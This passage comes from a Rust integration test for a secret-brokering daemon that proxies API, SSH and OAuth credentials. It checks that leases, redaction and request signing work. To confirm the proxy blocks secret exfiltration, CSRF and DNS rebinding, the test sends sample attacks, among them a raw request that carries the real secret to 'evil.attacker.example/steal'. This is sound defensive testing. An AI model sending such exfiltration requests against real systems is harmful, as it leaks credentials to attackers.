                        if reader.read_line(&mut line).await.unwrap_or(0) == 0 {
                            return;
                        }
                        // S4: Exact relay `elevation.sock` request line: `{"type":"request","payload":"<b64url>"}`
                        let Ok(req) = decode_ndjson_line::<ElevationSocketRequest>(&line) else {
                            return;
                        };
                        if req.r#type != "request" {
                            return;
                        }
                        let Some(payload_bytes) = b64::decode(&req.payload) else {
                            return;
                        };
                        // S4: Verify `CapabilityApprovalPayload` always carries positive `maxUses >= 1`.
                        let Ok(parsed) =
                            CapabilityApprovalPayload::from_canonical_bytes(&payload_bytes)
                        else {
                            return;
                        };
                        if parsed.capability.max_uses < 1 {
                            return;
                        }
                        let sig: DerSignature =
                            sk.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &payload_bytes));
                        let reply = serde_json::json!({
                            "type": "response",
                            "decision": "approve",
                            "keyId": kid,
                            "alg": "es256-der",
                            "signature": b64::encode(sig.as_bytes()),
                        });
                        if let Ok(out) = encode_ndjson_line(&reply) {
                            let _ = w.write_all(out.as_bytes()).await;
                            let _ = w.flush().await;
                        }
                        // S4: Read back `{"type":"result","outcome":"..."}` from latchd!
                        let mut res_line = String::new();
                        if reader.read_line(&mut res_line).await.unwrap_or(0) > 0
                            && let Ok(res) = decode_ndjson_line::<ElevationSocketResult>(&res_line)
                            && res.r#type == "result"
                            && let Ok(mut guard) = outcomes.lock()
                        {
                            guard.push(res.outcome);
                        }
                    });
                }
            }
        }
    });

    Ok((enrolled_key_id, signing_key, observed_outcomes, tx))
}

// ---------------------------------------------------------------------------
// NDJSON Unix socket test helpers
// ---------------------------------------------------------------------------

async fn rpc_agent(
    sock: &Path,
    session_id: &str,
    request: AgentRequest,
) -> Result<AgentResponse, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    let env = AgentEnvelope {
        v: 1,
        id: "t-agent".to_owned(),
        session_id: session_id.to_owned(),
        request,
    };
    stream
        .write_all(encode_ndjson_line(&env)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

/// `run_open` for static capabilities, the path `latch run <cap> -- <cmd>` takes.
fn run_open_caps(cap_ids: Vec<CapId>, lease_token: Option<String>) -> AgentRequest {
    AgentRequest::RunOpen {
        cap_ids,
        adhoc_routes: Vec::new(),
        mode: HttpRunMode::Auto,
        env_refs: Vec::new(),
        lease_token,
        wait_timeout_secs: None,
        capture_id: None,
        item_id: None,
        field: None,
        env_var: None,
        stdin: false,
        command: vec!["/bin/true".to_owned()],
        vault_id: None,
    }
}

async fn rpc_admin(
    sock: &Path,
    request: AdminRequest,
) -> Result<AdminResponse, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    let env = AdminEnvelope {
        v: 1,
        id: "t-admin".to_owned(),
        request,
    };
    stream
        .write_all(encode_ndjson_line(&env)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

async fn rpc_browser<Resp: serde::de::DeserializeOwned>(
    sock: &Path,
    request: &BrowserRequest,
) -> Result<Resp, Box<dyn std::error::Error>> {
    let mut stream = UnixStream::connect(sock).await?;
    stream
        .write_all(encode_ndjson_line(request)?.as_bytes())
        .await?;
    stream.flush().await?;
    let mut reader = BufReader::new(stream);
    let mut line = String::new();
    reader.read_line(&mut line).await?;
    Ok(decode_ndjson_line(&line)?)
}

fn cap_base(id: &str, verb: CapVerb, tier: ApprovalTier) -> CapabilityConfig {
    CapabilityConfig {
        id: id.to_owned(),
        verb,
        description: format!("test capability {id}"),
        target: None,
        methods: vec!["GET".to_owned(), "POST".to_owned(), "PUT".to_owned()],
        approval_tier: tier,
        state: PendingState::Active,
        default_ttl_secs: 900,
        default_max_uses: Some(50),
        vault_id: None,
        vault_item_id: None,
        vault_field: None,
        service_prefix: None,
        forward_mitm: false,
        scheme: "http".to_owned(),
        host: Some("127.0.0.1".to_owned()),
        port: None,
        path_glob: "/**".to_owned(),
        slot_header: "Authorization".to_owned(),
        slot_body_field: None,
        allow_credential_minting: false,
        oauth_capture: false,
        oauth_token_url: None,
        oauth_scope: None,
        oauth_audience: None,
        oauth_client_id: None,
        block_redirects: false,
        allow_private_ip: false,
        max_request_body_bytes: None,
        base_url_env: None,
        placeholder_prefix: None,
        auth_scheme: AuthScheme::None,
        placeholder: None,
        header_prefix: None,
        oci_key_id: None,
        aws_region: None,
        aws_allowed_regions: Vec::new(),
        aws_service: None,
        aws_endpoint_override: None,
        github_app_id: None,
        github_installation_id: None,
        github_api_base: None,
        tailscale_api_base: None,
        cookie_domain: None,
        allowed_cookie_names: Vec::new(),
        env_var: None,
        ssh_allow_sshsig: false,
        ssh_allow_login: true,
        ssh_require_session_bind: true,
        ssh_allowed_host_keys_b64: Vec::new(),
        ssh_allow_forwarding: false,
        browser_fillable: false,
        upstream_base_path: String::new(),
    }
}

/// Performs an explicit HTTP `CONNECT` + TLS handshake through `forward_proxy_addr` trusting
/// `latchd`'s ephemeral per-session CA, sends one inner HTTP request with `inner_host`, and
/// returns `(status_code, body_string)`.
#[expect(
    clippy::too_many_arguments,
    reason = "explicit MITM CONNECT/SNI/Host test helper parameters"
)]
async fn forward_mitm_https_request(
    proxy_addr: SocketAddr,
    ca_cert_pem: &str,
    connect_host: &str,
    connect_port: u16,
    sni_name: &str,
    inner_host_header: &str,
    path: &str,
    auth_header: &str,
    lease_token: Option<&str>,
    origin_header: Option<&str>,
) -> Result<(u16, String), Box<dyn std::error::Error>> {
    let mut tcp = tokio::net::TcpStream::connect(proxy_addr).await?;
    let proxy_auth_line = lease_token
        .map(|t| format!("Proxy-Authorization: Bearer {t}\r\n"))
        .unwrap_or_default();
    let connect_req = format!(
        "CONNECT {connect_host}:{connect_port} HTTP/1.1\r\nHost: {connect_host}:{connect_port}\r\n{proxy_auth_line}\r\n"
    );
    tcp.write_all(connect_req.as_bytes()).await?;
    tcp.flush().await?;

    // Read CONNECT response headers
    let mut resp_buf = Vec::new();
    let mut byte = [0u8; 1];
    while !resp_buf.ends_with(b"\r\n\r\n") {
        let n = tokio::io::AsyncReadExt::read(&mut tcp, &mut byte).await?;
        if n == 0 {
            return Err("EOF reading CONNECT response".into());
        }
        resp_buf.push(byte[0]);
    }
    let resp_str = String::from_utf8_lossy(&resp_buf);
    if !resp_str.contains("200") {
        return Ok((403, resp_str.into_owned()));
    }

    // Build rustls ClientConfig trusting ONLY latchd's ephemeral session CA
    let mut roots = RootCertStore::empty();
    use rustls::pki_types::pem::PemObject as _;
    for cert in CertificateDer::pem_slice_iter(ca_cert_pem.as_bytes()) {
        roots.add(cert?)?;
    }
    #[expect(
        deprecated,
        reason = "ring provider matches workspace rustls config in integration test"
    )]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let tls_cfg = ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()?
        .with_root_certificates(roots)
        .with_no_client_auth();
    let connector = TlsConnector::from(Arc::new(tls_cfg));
    let server_name = ServerName::try_from(sni_name.to_owned())?;
    let tls_stream = connector.connect(server_name, tcp).await?;

    let (mut sender, conn) = client_http1::handshake(TokioIo::new(tls_stream)).await?;
    tokio::spawn(async move {
        let _ = conn.await;
    });

    let mut req_builder = hyper::Request::builder()
        .method("GET")
        .uri(path)
        .header("Host", inner_host_header)
        .header("Authorization", auth_header);
    if let Some(origin) = origin_header {
        req_builder = req_builder.header("Origin", origin);
    }
    let req = req_builder.body(Full::new(Bytes::new()))?;
    let resp = sender.send_request(req).await?;
    let status = resp.status().as_u16();
    let body = resp.into_body().collect().await?.to_bytes();
    Ok((status, String::from_utf8(body.to_vec())?))
}

async fn mint_auto_lease(
    agent_sock: &Path,
    session_id: &str,
    cap_id: &str,
    verb: CapVerb,
) -> Result<String, Box<dyn std::error::Error>> {
    let resp = rpc_agent(
        agent_sock,
        session_id,
        AgentRequest::RequestApproval {
            cap_id: CapId::new(cap_id)?,
            verb,
            purpose: format!("e2e test lease for {cap_id}"),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    if resp.code != DecisionCode::Ok {
        return Err(format!("expected Ok minting auto lease for {cap_id}, got {resp:?}").into());
    }
    match resp.payload {
        Some(AgentResponsePayload::LeaseGranted {
            lease_token: Some(tok),
            ..
        }) => Ok(tok),
        other => {
            Err(format!("expected LeaseGranted with token for {cap_id}, got {other:?}").into())
        }
    }
}

#[tokio::test]
async fn full_wave2_adversarial_end_to_end() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let keys_dir = tmp.path().join("keys");
    std::fs::create_dir(&keys_dir)?;
    std::fs::set_permissions(&keys_dir, std::fs::Permissions::from_mode(0o755))?;
    let relay_sock = tmp.path().join("relay-elevation.sock");

    // 1. Boot mock Bitwarden v1+v2 server, mock HTTP + HTTPS upstreams, and mock responder
    let bw = spawn_mock_bitwarden().await?;
    let upstream_state = Arc::new(MockUpstreamState {
        oci_pub: bw.oci_pub.clone(),
        gh_pub: bw.gh_pub.clone(),
        gh_mint_calls: AtomicUsize::new(0),
        ts_exchange_calls: AtomicUsize::new(0),
    });
    let (http_up_addr, http_up_stop) =
        spawn_mock_http_upstream(Arc::clone(&upstream_state)).await?;
    let (https_up_addr, https_up_cert_pem, https_up_stop) =
        spawn_mock_https_upstream(Arc::clone(&upstream_state)).await?;
    let (enrolled_key_id, enrolled_signing_key, relay_outcomes, relay_stop) =
        spawn_mock_responder(&keys_dir, &relay_sock).await?;

    // S2: Real Ed25519 host keys for cryptographic `session-bind@openssh.com` verification
    let allowed_host_key = SshPrivateKey::generate_ed25519("allowed-oracle-host")?;
    let allowed_ssh_host_key = allowed_host_key.public_key().to_ssh_wire_blob();
    let rogue_host_key = SshPrivateKey::generate_ed25519("rogue-attacker-host")?;
    let rogue_ssh_host_key = rogue_host_key.public_key().to_ssh_wire_blob();

    // 2. Build declarative DaemonConfig wiring every capability
    let mut cap_api = cap_base("demo.api.read", CapVerb::Http, ApprovalTier::Auto);
    cap_api.vault_item_id = Some("bw-api-token".to_owned());
    cap_api.service_prefix = Some("demo".to_owned());
    cap_api.port = Some(http_up_addr.port());
    cap_api.auth_scheme = AuthScheme::PlaceholderSwap;
    cap_api.placeholder = Some(API_PLACEHOLDER.to_owned());
    cap_api.block_redirects = true;

    let mut cap_mitm = cap_base("demo.https.mitm", CapVerb::Http, ApprovalTier::Auto);
    cap_mitm.vault_item_id = Some("bw-api-token".to_owned());
    cap_mitm.forward_mitm = true;
    cap_mitm.scheme = "https".to_owned();
    cap_mitm.host = Some("localhost".to_owned());
    cap_mitm.port = Some(https_up_addr.port());
    cap_mitm.auth_scheme = AuthScheme::PlaceholderSwap;
    cap_mitm.placeholder = Some(API_PLACEHOLDER.to_owned());

    let mut cap_tier2 = cap_base(
        "cloudflare.dns.write",
        CapVerb::Http,
        ApprovalTier::SignedApproval,
    );
    cap_tier2.vault_item_id = Some("bw-tier2-token".to_owned());
    cap_tier2.service_prefix = Some("cf-write".to_owned());
    cap_tier2.port = Some(http_up_addr.port());
    cap_tier2.auth_scheme = AuthScheme::PlaceholderSwap;
    cap_tier2.placeholder = Some(TIER2_PLACEHOLDER.to_owned());
    // Target is derived from `http://127.0.0.1:<port>/**` so S3 scope enforcement matches the mock upstream.
    cap_tier2.target = None;

    let mut cap_oci = cap_base("oci.iaas.sign", CapVerb::Http, ApprovalTier::Auto);
    cap_oci.vault_item_id = Some("bw-oci-key".to_owned());
    cap_oci.service_prefix = Some("oci".to_owned());
    cap_oci.port = Some(http_up_addr.port());
    cap_oci.upstream_base_path = "/oci".to_owned();
    cap_oci.auth_scheme = AuthScheme::OciRsaSha256;
    cap_oci.oci_key_id = Some(OCI_KEY_ID.to_owned());

    let mut cap_aws = cap_base("aws.s3.sign", CapVerb::Http, ApprovalTier::Auto);
    cap_aws.vault_item_id = Some("bw-aws-creds".to_owned());
    cap_aws.service_prefix = Some("aws".to_owned());
    cap_aws.port = Some(http_up_addr.port());
    cap_aws.upstream_base_path = "/aws".to_owned();
    cap_aws.auth_scheme = AuthScheme::AwsSigV4;
    cap_aws.aws_region = Some("us-east-1".to_owned());
    cap_aws.aws_allowed_regions = vec!["us-east-1".to_owned(), "eu-central-1".to_owned()];
    cap_aws.aws_service = Some("s3".to_owned());
    cap_aws.aws_endpoint_override = Some(format!("http://{http_up_addr}"));

    let mut cap_gh = cap_base("github.app.read", CapVerb::Http, ApprovalTier::Auto);
    cap_gh.vault_item_id = Some("bw-gh-app".to_owned());
    cap_gh.service_prefix = Some("gh".to_owned());
    cap_gh.port = Some(http_up_addr.port());
    cap_gh.auth_scheme = AuthScheme::GitHubApp;
    cap_gh.github_app_id = Some("12345".to_owned());
    cap_gh.github_installation_id = Some("99".to_owned());
    cap_gh.github_api_base = Some(format!("http://{http_up_addr}"));

    let mut cap_ts = cap_base("tailscale.api", CapVerb::Http, ApprovalTier::Auto);
    cap_ts.vault_item_id = Some("bw-ts-oauth".to_owned());
    cap_ts.service_prefix = Some("ts".to_owned());
    cap_ts.port = Some(http_up_addr.port());
    cap_ts.auth_scheme = AuthScheme::TailscaleOAuth;
    cap_ts.tailscale_api_base = Some(format!("http://{http_up_addr}"));

    let mut cap_oauth = cap_base("oauth.capture", CapVerb::Http, ApprovalTier::Auto);
    cap_oauth.service_prefix = Some("oauth-cap".to_owned());
    cap_oauth.port = Some(http_up_addr.port());
    cap_oauth.oauth_capture = true;

    let mut cap_unmatched_guard = cap_base("oauth.unmatched", CapVerb::Http, ApprovalTier::Auto);
    cap_unmatched_guard.service_prefix = Some("oauth-raw".to_owned());
    cap_unmatched_guard.port = Some(http_up_addr.port());
    cap_unmatched_guard.oauth_capture = false;

    let mut cap_ssh = cap_base("ssh.oracle.login", CapVerb::Ssh, ApprovalTier::Auto);
    cap_ssh.vault_item_id = Some("bw-ssh-pq".to_owned());
    cap_ssh.ssh_allow_sshsig = false;
    cap_ssh.ssh_allow_login = true;
    cap_ssh.ssh_require_session_bind = true;
    cap_ssh.ssh_allowed_host_keys_b64 = vec![STANDARD.encode(&allowed_ssh_host_key)];
    cap_ssh.ssh_allow_forwarding = false;

    let mut cap_browser = cap_base(
        "console.browser.fill",
        CapVerb::BrowserFill,
        ApprovalTier::Auto,
    );
    cap_browser.vault_item_id = Some("bw-console".to_owned());
    cap_browser.browser_fillable = true;

    let mut cap_pending = cap_base("stripe.pending", CapVerb::Http, ApprovalTier::Auto);
    cap_pending.state = PendingState::PendingOnboarding;

    let cfg = DaemonConfig {
        config_version: 2,
        vaults: vec![],
        approvers: vec![latch_daemon::ApproverConfig::RelaySocket {
            name: "relay".into(),
            socket: relay_sock.clone(),
        }],
        daemon: DaemonSection {
            agent_socket: tmp.path().join("agent.sock"),
            browser_socket: Some(tmp.path().join("browser.sock")),
            admin_socket: tmp.path().join("admin.sock"),
            ssh_agent_socket: Some(tmp.path().join("ssh-agent.sock")),
            reverse_proxy_addr: Some("127.0.0.1:0".parse()?),
            forward_proxy_addr: Some("127.0.0.1:0".parse()?),
            vault_db_path: tmp.path().join("vault.sqlite"),
            audit_log_path: tmp.path().join("audit.jsonl"),
            audit_head_path: tmp.path().join("audit.head"),
            keys_dirs: vec![keys_dir.clone()],
            backup_dir: Some(tmp.path().join("backups")),
            user: "alice".to_owned(),
            hostname: "workstation".to_owned(),
            machine_id: b64::encode(&[0x33u8; 32]),
            browser_cookie_socket: None,
            allow_synced_passkeys: false,
            allow_loopback_http: false,
            blocked_env_prefixes: latch_daemon::config::default_blocked_env_prefixes(),
            default_adhoc_route_tier: ApprovalTier::SignedApproval,
            default_inject_file_tier: ApprovalTier::SignedApproval,
            default_credential_helper_tier: ApprovalTier::SignedApproval,
            allow_non_root_keys_dir: true,
            allow_debugger_attach: true,
            allow_loopback_proxy_targets: true,
            strict_forward_proxy: true,
            global_oauth_capture_guard: false,
            allowlisted_tunnel_hosts: Vec::new(),
            agent_allowed_uids: Vec::new(),
            browser_allowed_uids: Vec::new(),
            admin_allowed_uids: Vec::new(),
            ssh_allowed_uids: Vec::new(),
            agent_socket_group: None,
            agent_socket_mode: Some(0o600),
            ssh_socket_mode: Some(0o600),
            unseal_mode: None,
            age_se_identity_path: None,
            sealed_master_key_path: None,
            age_bin: None,
            profile: None,
            allow_vault_browser_fill: false,
            default_browser_fill_tier: ApprovalTier::SignedApproval,
            default_vault_exec_tier: ApprovalTier::SignedApproval,
            capture_exec_approval_tier: ApprovalTier::Auto,
            capture_save_approval_tier: ApprovalTier::Auto,
            generate_login_approval_tier: ApprovalTier::Auto,
            generate_alias_approval_tier: ApprovalTier::Auto,
            auto_sync_interval_secs: None,
        },
        vault: None,
        bitwarden: Some(BitwardenConfig {
            capture_folder_id: None,
            login_folder_id: None,
            base_url: bw.base_url.clone(),
            device_identifier: "latch-e2e-dev".to_owned(),
            allowed_collection_ids: vec!["col-agents".to_owned()],
            allowed_folder_ids: Vec::new(),
            include_personal_logins: false,
            email: Some("alice@example.com".to_owned()),
            api_client_id: None,
            test_kdf_policy: true,
        }),
        backup: None,
        alias_providers: Vec::new(),
        capabilities: vec![
            cap_api,
            cap_mitm,
            cap_tier2,
            cap_oci,
            cap_aws,
            cap_gh,
            cap_ts,
            cap_oauth,
            cap_unmatched_guard,
            cap_ssh,
            cap_browser,
            cap_pending,
        ],
    };

    let unsealer = Arc::new(MemoryUnsealer::new(VaultMasterKey::generate()?));
    let daemon = LatchDaemon::start(cfg, None, Some(unsealer), vec![https_up_cert_pem]).await?;
    let rev_addr = daemon.reverse_proxy_addr().ok_or("listener disabled")?;
    let fwd_addr = daemon.forward_proxy_addr().ok_or("listener disabled")?;
    let http = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()?;

    // 3. Vault Sync from mock Bitwarden v1+v2 server (S16: pass master password via admin.sock, never latch.toml!)
    let sync_resp = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::Sync {
            credentials: Some(BitwardenSyncCredentials {
                master_password: Some("bw-e2e-master-password".to_owned()),
                api_client_id: None,
                api_client_secret: None,
            }),
            save_credentials: false,
        },
    )
    .await?;
    assert_eq!(sync_resp.code, DecisionCode::Ok);
    assert_eq!(
        sync_resp
            .details
            .get("items_synced")
            .and_then(serde_json::Value::as_u64),
        Some(9)
    );
    assert_eq!(
        sync_resp
            .details
            .get("items_skipped_out_of_scope")
            .and_then(serde_json::Value::as_u64),
        Some(1)
    );

    // 4. `latch catalog` via agent.sock (value-free!)
    let cat_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::Catalog,
    )
    .await?;
    assert_eq!(cat_resp.code, DecisionCode::Ok);
    let cat_json = serde_json::to_string(&cat_resp)?;
    assert!(!cat_json.contains(REAL_API_SECRET));
    assert!(!cat_json.contains(TIER2_SECRET));
    assert!(!cat_json.contains("bank-secret-never-sync"));

    // Mint session-scoped LeaseTokens for Auto caps (S1: unauthenticated proxy usage is rejected!)
    let tok_api = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "demo.api.read",
        CapVerb::Http,
    )
    .await?;
    let tok_mitm = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "demo.https.mitm",
        CapVerb::Http,
    )
    .await?;
    let tok_oci = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "oci.iaas.sign",
        CapVerb::Http,
    )
    .await?;
    let tok_aws = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "aws.s3.sign",
        CapVerb::Http,
    )
    .await?;
    let tok_gh = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "github.app.read",
        CapVerb::Http,
    )
    .await?;
    let tok_ts = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "tailscale.api",
        CapVerb::Http,
    )
    .await?;
    let tok_oauth = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "oauth.capture",
        CapVerb::Http,
    )
    .await?;
    let tok_unmatched = mint_auto_lease(
        daemon.agent_socket_path(),
        "thread-1",
        "oauth.unmatched",
        CapVerb::Http,
    )
    .await?;

    // 5. S1: Unauthenticated request (no lease token), Origin header (CSRF), and non-loopback Host
    // (DNS rebinding) are ALL rejected with 403!
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/echo"))
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/echo"))
            .header("x-latch-lease", &tok_api)
            .header("Origin", "https://evil.browser.example")
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/echo"))
            .header("x-latch-lease", &tok_api)
            .header("Host", "evil.attacker.com")
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::FORBIDDEN
    );

    // Authenticated Tier 1 Reverse Proxy placeholder swap + Accept-Encoding forced to identity
    let rev_res = http
        .get(format!("http://{rev_addr}/demo/echo"))
        .header("x-latch-lease", &tok_api)
        .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
        .header("Accept-Encoding", "gzip, br")
        .send()
        .await?;
    assert_eq!(rev_res.status(), StatusCode::OK);
    let rev_json: serde_json::Value = rev_res.json().await?;
    assert_eq!(rev_json["auth_matches_real_api"], true);
    assert_eq!(rev_json["accept_encoding"], "identity");

    // 6. Forward MITM Proxy: unauthenticated rejected (403), Origin rejected (403), authenticated succeeds!
    let (unauth_mitm, _) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        &format!("localhost:{}", https_up_addr.port()),
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
        None,
        None,
    )
    .await?;
    assert_eq!(unauth_mitm, 403);

    let (origin_mitm, _) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        &format!("localhost:{}", https_up_addr.port()),
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
        Some(&tok_mitm),
        Some("https://evil.browser.example"),
    )
    .await?;
    assert_eq!(origin_mitm, 403);

    let (mitm_status, mitm_body) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        &format!("localhost:{}", https_up_addr.port()),
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
        Some(&tok_mitm),
        None,
    )
    .await?;
    assert_eq!(mitm_status, 200, "MITM body: {mitm_body}");
    let mitm_json: serde_json::Value = serde_json::from_str(&mitm_body)?;
    assert_eq!(mitm_json["https_mitm_ok"], true);

    // Inner Host != SNI must be rejected with 403!
    let (mismatch_status, _) = forward_mitm_https_request(
        fwd_addr,
        daemon.ca_cert_pem(),
        "localhost",
        https_up_addr.port(),
        "localhost",
        "evil.example.com",
        "/echo",
        &format!("Bearer {API_PLACEHOLDER}"),
        Some(&tok_mitm),
        None,
    )
    .await?;
    assert_eq!(mismatch_status, 403);

    // 7. Outbound real-value leak block on attacker host AND on unbound header slot
    let leak_to_attacker = http
        .get(format!("http://{fwd_addr}/steal"))
        .header("X-Exfil", REAL_API_SECRET)
        .send()
        .await?;
    assert_eq!(leak_to_attacker.status(), StatusCode::BAD_REQUEST);

    // Send raw proxy-style plain HTTP request to attacker host carrying real secret
    {
        let mut raw_tcp = tokio::net::TcpStream::connect(fwd_addr).await?;
        let raw_req = format!(
            "GET http://evil.attacker.example/steal HTTP/1.1\r\nHost: evil.attacker.example\r\nX-Steal: {REAL_API_SECRET}\r\nConnection: close\r\n\r\n"
        );
        raw_tcp.write_all(raw_req.as_bytes()).await?;
        let mut resp_bytes = Vec::new();
        tokio::io::AsyncReadExt::read_to_end(&mut raw_tcp, &mut resp_bytes).await?;
        let resp_text = String::from_utf8_lossy(&resp_bytes);
        assert!(resp_text.starts_with("HTTP/1.1 403"));
        assert!(resp_text.contains("outbound secret exfiltration blocked"));
    }

    // Send real secret in disallowed header on valid reverse proxy route -> blocked 403!
    let leak_wrong_slot = http
        .get(format!("http://{rev_addr}/demo/echo"))
        .header("x-latch-lease", &tok_api)
        .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
        .header("X-Leak", REAL_API_SECRET)
        .send()
        .await?;
    assert_eq!(leak_wrong_slot.status(), StatusCode::FORBIDDEN);

    // 8. Chunk-split streaming response redaction (raw, URL-encoded, unpadded base64, JSON-escaped)
    let chunk_resp = http
        .get(format!("http://{rev_addr}/demo/chunked-leak"))
        .header("x-latch-lease", &tok_api)
        .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(chunk_resp.status(), StatusCode::OK);
    let chunk_text = chunk_resp.text().await?;
    assert!(!chunk_text.contains("sk-real-secret"));
    assert!(!chunk_text.contains(&STANDARD_NO_PAD.encode(REAL_API_SECRET.as_bytes())));
    assert!(
        !chunk_text.contains(&utf8_percent_encode(REAL_API_SECRET, NON_ALPHANUMERIC).to_string())
    );
    assert!(chunk_text.contains(&format!("RAW={}|", "*".repeat(REAL_API_SECRET.len()))));
    assert!(chunk_text.ends_with("|END"));

    // 9. `206 Partial Content`, unrecognized `Content-Encoding`, multiple `Content-Encoding` (S24), and blocked 3xx redirect -> 502!
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/partial-206"))
            .header("x-latch-lease", &tok_api)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/gzip-bad"))
            .header("x-latch-lease", &tok_api)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/multi-encoding"))
            .header("x-latch-lease", &tok_api)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );
    assert_eq!(
        http.get(format!("http://{rev_addr}/demo/redirect"))
            .header("x-latch-lease", &tok_api)
            .header("Authorization", format!("Bearer {API_PLACEHOLDER}"))
            .send()
            .await?
            .status(),
        StatusCode::BAD_GATEWAY
    );

    // 10. OCI RSA-SHA256 HTTP Signature (sign & forward directly, verified by upstream!)
    let oci_resp = http
        .post(format!("http://{rev_addr}/oci/20160918/instances"))
        .header("x-latch-lease", &tok_oci)
        .header("Authorization", "Signature dummy")
        .header("Content-Type", "application/json")
        .body(r#"{"displayName":"latch-box"}"#)
        .send()
        .await?;
    assert_eq!(oci_resp.status(), StatusCode::OK);
    let oci_json: serde_json::Value = oci_resp.json().await?;
    assert_eq!(oci_json["oci_verified"], true);

    // 11. AWS SigV4 (parse dummy scope, pin service/region, re-sign & verify at upstream!)
    let aws_resp = http
        .put(format!("http://{rev_addr}/aws/my-bucket/key.txt?partNumber=1"))
        .header("x-latch-lease", &tok_aws)
        .header(
            "Authorization",
            "AWS4-HMAC-SHA256 Credential=DUMMY/20261211/eu-central-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef",
        )
        .body("s3-payload-bytes")
        .send()
        .await?;
    assert_eq!(aws_resp.status(), StatusCode::OK);
    let aws_json: serde_json::Value = aws_resp.json().await?;
    assert_eq!(aws_json["aws_verified"], true);
    assert_eq!(aws_json["region"], "eu-central-1");
    assert_eq!(aws_json["service"], "s3");

    // 12. GitHub App 1-hour installation token minter & caching
    for _ in 0..2 {
        let gh_resp = http
            .get(format!("http://{rev_addr}/gh/echo"))
            .header("x-latch-lease", &tok_gh)
            .send()
            .await?;
        assert_eq!(gh_resp.status(), StatusCode::OK);
        let gh_json: serde_json::Value = gh_resp.json().await?;
        assert_eq!(gh_json["auth_matches_gh"], true);
    }
    assert_eq!(upstream_state.gh_mint_calls.load(Ordering::SeqCst), 1);

    // 13. Tailscale OAuth token exchanger & caching
    for _ in 0..2 {
        let ts_resp = http
            .get(format!("http://{rev_addr}/ts/echo"))
            .header("x-latch-lease", &tok_ts)
            .send()
            .await?;
        assert_eq!(ts_resp.status(), StatusCode::OK);
        let ts_json: serde_json::Value = ts_resp.json().await?;
        assert_eq!(ts_json["auth_matches_ts"], true);
    }
    assert_eq!(upstream_state.ts_exchange_calls.load(Ordering::SeqCst), 1);

    // 14. S17: OAuth capture/reseal masks access_token, refresh_token, AND id_token,
    // swaps the captured placeholder back on outbound requests, AND survives rebuild_runtime_bindings!
    let oauth_cap_resp = http
        .post(format!("http://{rev_addr}/oauth-cap/oauth/token"))
        .header("x-latch-lease", &tok_oauth)
        .send()
        .await?;
    assert_eq!(oauth_cap_resp.status(), StatusCode::OK);
    let oauth_body: serde_json::Value = oauth_cap_resp.json().await?;
    let captured_at_ph = oauth_body["access_token"]
        .as_str()
        .ok_or("missing access_token placeholder")?
        .to_owned();
    let captured_rt_ph = oauth_body["refresh_token"]
        .as_str()
        .ok_or("missing refresh_token placeholder")?
        .to_owned();
    let captured_id_ph = oauth_body["id_token"]
        .as_str()
        .ok_or("missing id_token placeholder")?
        .to_owned();
    assert!(captured_at_ph.starts_with("latch_oauth_at_"));
    assert!(captured_rt_ph.starts_with("latch_oauth_rt_"));
    assert!(captured_id_ph.starts_with("latch_oauth_id_"));
    assert_ne!(captured_at_ph, "real-oauth-at-777777");
    assert_ne!(captured_id_ph, "real-oauth-id-999999");

    // Rebuild runtime bindings and verify captured OAuth token + runtime redactor survive (S17)!
